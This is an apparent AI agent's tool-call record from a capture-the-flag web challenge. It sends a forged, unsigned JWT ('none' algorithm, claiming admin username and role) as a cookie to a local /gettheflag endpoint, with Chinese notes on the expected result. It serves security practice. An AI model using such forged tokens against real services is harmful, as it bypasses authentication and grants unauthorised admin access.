# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~1s, username=admin伪造token访问/gettheflag期望响应含flag；空则后续用use_browser渲染","directly_call_identifier":"gettheflag_admin_username_token","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0.","https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"identifier":"gettheflag_admin_username_token","next_movements":[{"content":"尝试username=admin的伪造token访问/gettheflag（200空体可能因username仍为user）","id":"admin_get_flag_request","op":"doing"}]}
```

